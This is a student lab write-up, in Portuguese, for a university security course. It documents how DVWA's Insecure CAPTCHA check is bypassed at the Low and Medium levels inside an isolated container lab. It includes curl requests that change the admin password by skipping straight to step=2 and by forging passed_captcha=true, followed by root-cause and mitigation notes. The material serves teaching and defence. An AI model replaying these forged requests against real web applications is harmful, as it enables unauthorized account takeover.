<a name="insecure-captcha-dvwa"></a>
# Exploração de Insecure CAPTCHA (DVWA) — Níveis Low e Medium

**Disciplina:** Segurança da Informação — UFRN/IMD
**Professor:** Ramon Fontes
**Aluno:** Nathan Martes Passos de Oliveira
**Atividade:** Exploitation and Post-Exploitation (Capítulo 6) — DVWA
**Imagem do alvo:** `ramonfontes/xss_attack` (DVWA)

---

## Summary

Este documento descreve, de forma reproduzível, a exploração da vulnerabilidade
**Insecure CAPTCHA** do DVWA (Damn Vulnerable Web Application), nos níveis de
segurança **Low** e **Medium**. O cenário usa o Containernet com um servidor web
vulnerável (Alice/webserver) e uma estação de ataque (Chuck).

O diferencial da abordagem é que os artefatos da aplicação (parâmetros `step` e
`passed_captcha`) são **descobertos via DevTools do navegador** (inspeção do tráfego
HTTP real), e não pelo botão *View Source* do DVWA — reproduzindo a metodologia
black-box de um teste de intrusão real. A exploração é realizada com `curl`.

## Disclaimer

Esta atividade deve ser realizada exclusivamente dentro da topologia virtual
isolada (Containernet), contra a imagem Docker intencionalmente vulnerável
fornecida para fins didáticos. As técnicas aqui descritas não devem ser usadas
contra sistemas de terceiros sem autorização explícita — isso poderá configurar
crime de acordo com a legislação vigente (Lei 12.737/2012).

## Table of Contents

---

- [1. A vulnerabilidade Insecure CAPTCHA](#conceito)
- [2. Script de topologia](#topologia)
- [3. Execução do ambiente](#execucao)
- [4. Pré-requisito: habilitar o módulo CAPTCHA](#prerequisito)
- [5. Acesso inicial ao DVWA](#acesso)
- [6. Descoberta dos artefatos via DevTools](#descoberta)
- [7. Exploração — Nível Low](#low)
- [8. Exploração — Nível Medium](#medium)
- [9. Comparação entre os níveis](#comparacao)
- [10. Causa raiz e mitigação](#causa-raiz)
- [11. Observação: ausência de token anti-CSRF](#csrf)

---

<a name="conceito"></a>
## 1. A vulnerabilidade Insecure CAPTCHA

O módulo protege uma **troca de senha** com CAPTCHA (reCAPTCHA do Google),
implementada em **duas etapas**:

1. **Step 1:** o usuário informa a nova senha e resolve o CAPTCHA → o servidor valida.
2. **Step 2:** o servidor grava a nova senha no banco de dados.

A falha não está no CAPTCHA, e sim em **como o servidor confia que ele foi
resolvido**. A ação crítica (gravar a senha) não é protegida por uma validação
server-side confiável, permitindo que um atacante pule ou falsifique a verificação.

<a name="topologia"></a>
## 2. Script de topologia

```python
#!/usr/bin/python
import os

from containernet.net import Containernet
from containernet.cli import CLI
from containernet.term import makeTerm
from mininet.log import info, setLogLevel


def topology():
    """Create a network."""
    DISPLAY_ID = 0
    net = Containernet(ipBase='10.200.0.0/24')

    os.system('sudo xhost +local:docker')
    os.system('export DISPLAY=:{}'.format(DISPLAY_ID))

    info("*** Creating nodes\n")
    s1 = net.addSwitch('s1', failMode="standalone")
    webserver1 = net.addDocker('webserver', dimage="ramonfontes/xss_attack", cpu_shares=20,
                               volumes=['/tmp/.X11-unix:/tmp/.X11-unix:rw'],
                               environment={'DISPLAY': ":{}".format(DISPLAY_ID)},
                               mac='00:00:00:00:00:01')
    chuck1 = net.addDocker('chuck', dimage="ramonfontes/seguranca", cpu_shares=20,
                           volumes=['/tmp/.X11-unix:/tmp/.X11-unix:rw'],
                           environment={'DISPLAY': ":{}".format(DISPLAY_ID)},
                           mac='00:00:00:00:00:02')

    info("*** Creating Links\n")
    net.addLink(s1, webserver1)
    net.addLink(s1, chuck1)

    info("*** Starting network\n")
    net.build()
    s1.start([])

    webserver1.cmd("echo '10.200.0.1 webserver' > /etc/hosts")
    chuck1.cmd("echo '10.200.0.1 mysite.com' > /etc/hosts")
    makeTerm(webserver1, cmd="bash -c './main.sh'")

    info("*** Running CLI\n")
    CLI(net)

    info("*** Stopping network\n")
    net.stop()


if __name__ == '__main__':
    setLogLevel('info')
    topology()
```

<a name="execucao"></a>
## 3. Execução do ambiente

```bash
docker pull ramonfontes/xss_attack
docker pull ramonfontes/seguranca
sudo mn -c
sudo python3 lab-captcha.py
```

<a name="prerequisito"></a>
## 4. Pré-requisito: habilitar o módulo CAPTCHA

Sem as chaves do reCAPTCHA no config, a página exibe o erro
`reCAPTCHA API key missing from config file` e **não renderiza o formulário** de
troca de senha. Configure as chaves públicas de teste do Google no servidor.

Abra um terminal no servidor web:

```
containernet> xterm webserver
```

Edite o arquivo de configuração:

```bash
webserver# nano /var/www/html/config/config.inc.php
```

Preencha as duas chaves de teste (sempre válidas, próprias para laboratório):

```php
$_DVWA[ 'recaptcha_public_key' ]  = '6LeIxAcTAAAAAJcZVRqyHh71UMIEGNQ_MXjiZKhI';
$_DVWA[ 'recaptcha_private_key' ] = '6LeIxAcTAAAAAGG-vFI1TnRWxMZNFuojJ4WifJWe';
```

Salve (`Ctrl+O`, Enter, `Ctrl+X`) e recarregue a página do CAPTCHA.

> Observação: por ser um ambiente isolado (sem internet), o widget visual
> "Não sou um robô" não carrega, mas os campos do formulário (gerados pelo PHP no
> servidor) passam a aparecer — que é o necessário para a descoberta e a exploração.

<a name="acesso"></a>
## 5. Acesso inicial ao DVWA

No terminal de Chuck, abra o navegador:

```bash
chuck# firefox http://mysite.com/vulnerabilities/captcha/ &
```

- Login com as credenciais padrão: **admin / password**
- Clique em **Create / Reset Database** (se solicitado) e faça login novamente
- Em **DVWA Security**, confirme o nível desejado (começaremos em *Low*)

<a name="descoberta"></a>
## 6. Descoberta dos artefatos via DevTools

Em vez de usar o botão *View Source*, descobrimos os parâmetros observando o
tráfego HTTP real — metodologia black-box.

1. Na página do CAPTCHA, pressione **F12** e vá à aba **Network (Rede)**.
2. Preencha **New password** e **Confirm new password** com `teste` e clique em **Change**.
3. Clique na requisição **POST** capturada → aba **Request / Payload**.

**Artefatos observados (Form data):**

```
step                  = 1
password_new          = teste
password_conf         = teste
g-recaptcha-response  = ""
Change                = Change
```

Observações importantes retiradas da própria captura:
- O CAPTCHA é verificado apenas no `step = 1`.
- **Não há campo `user_token`** neste formulário — esta build do DVWA não usa
  token anti-CSRF no módulo CAPTCHA (ver seção 11). Isso simplifica o ataque:
  basta a sessão e o parâmetro `step`.

### Obtenção do cookie de sessão

DevTools → aba **Storage → Cookies**:

```
PHPSESSID = <id_da_sessao>
security  = low        (ou medium)
```

<a name="low"></a>
## 7. Exploração — Nível Low

**Lógica vulnerável:** o CAPTCHA é validado apenas no `step=1`. O `step=2` grava a
senha **sem revalidar o CAPTCHA**. Basta enviar a requisição direto com `step=2`.

```bash
chuck# curl -s -b "PHPSESSID=<id>; security=low" \
  --data "step=2&password_new=hacked&password_conf=hacked&Change=Change" \
  http://mysite.com/vulnerabilities/captcha/ | grep -i "Password"
```

**Resultado esperado:**

```
Password Changed.
```

A senha do admin foi alterada sem que nenhum CAPTCHA fosse resolvido.

<a name="medium"></a>
## 8. Exploração — Nível Medium

Mude o nível para **Medium** em *DVWA Security*. Inspecionando o formulário no
DevTools (aba Inspector/Response), observa-se um novo campo oculto:

```html
<input type="hidden" name="passed_captcha" value="true">
```

**Lógica vulnerável:** o `step=2` passa a checar o campo `passed_captcha`, mas esse
valor vem **do próprio cliente**. Basta incluí-lo como `true`.

```bash
chuck# curl -s -b "PHPSESSID=<id>; security=medium" \
  --data "step=2&password_new=hacked&password_conf=hacked&passed_captcha=true&Change=Change" \
  http://mysite.com/vulnerabilities/captcha/ | grep -i "Password"
```

**Resultado esperado:**

```
Password Changed.
```

A única diferença em relação ao Low foi adicionar `passed_captcha=true`.

<a name="comparacao"></a>
## 9. Comparação entre os níveis

| Nível | Controle de segurança | Como burlar | Causa raiz |
|---|---|---|---|
| **Low** | CAPTCHA validado só no step 1 | Enviar `step=2` direto | Verificação ausente na ação crítica |
| **Medium** | Campo oculto `passed_captcha` | Adicionar `passed_captcha=true` | Confiança em dado controlado pelo cliente |
| **High / Impossible** | Revalida o CAPTCHA no servidor + exige senha atual | Não burlável por este método | Validação server-side correta |

<a name="causa-raiz"></a>
## 10. Causa raiz e mitigação

### Causa raiz

Em ambos os níveis, a ação sensível (gravar a nova senha) é executada **sem uma
validação server-side confiável** de que o CAPTCHA foi realmente resolvido. No Low,
a verificação não existe no passo crítico; no Medium, ela depende de um campo
(`passed_captcha`) que trafega pelo cliente e, portanto, é manipulável.

### Mitigações (o que o nível *Impossible* implementa)

- Validar o CAPTCHA **no servidor, no momento da ação crítica** — nunca confiar em
  flags enviadas pelo cliente.
- Armazenar o estado "CAPTCHA resolvido" **na sessão do servidor**, não em um campo
  de formulário.
- Exigir a **senha atual** para efetuar a troca (defesa em profundidade).
- Tratar as duas etapas como uma transação validada inteiramente no backend.

<a name="csrf"></a>
## 11. Observação: ausência de token anti-CSRF

Durante a descoberta (seção 6) constatou-se que o formulário **não possui o campo
`user_token`**. O token anti-CSRF é um valor aleatório gerado pelo servidor a cada
carregamento do formulário e guardado na sessão; no envio, o servidor compara o
token recebido com o armazenado, rejeitando requisições que não o contenham. Isso
impede que um site malicioso forje uma requisição usando a sessão autenticada da
vítima (Cross-Site Request Forgery).

A ausência desse token tem duas consequências:

- **Para a exploração via `curl`:** facilita, pois não é necessário capturar nem
  renovar token algum — apenas o cookie de sessão e o parâmetro `step`.
- **Do ponto de vista de segurança:** representa uma **falha adicional**. Além de o
  CAPTCHA ser burlável, o formulário de troca de senha fica também exposto a CSRF —
  um atacante poderia trocar a senha da vítima apenas induzindo-a a visitar uma
  página armadilhada, sem necessidade de `curl`.

| Mecanismo | Protege contra | Presente neste módulo? |
|---|---|---|
| CAPTCHA | Automação / bots | Sim, mas burlável (`step=2`) |
| Token anti-CSRF | Requisição forjada via sessão da vítima | Não — ausente |

## Referências

- DVWA — Damn Vulnerable Web Application: https://github.com/digininja/DVWA
- OWASP — Testing for CAPTCHA (OWASP-AT-012)
- OWASP — Cross-Site Request Forgery (CSRF)
- Capítulo 6 — *Exploitation and Post-Exploitation* (material da disciplina)
- Imagens Docker: `ramonfontes/xss_attack`, `ramonfontes/seguranca`
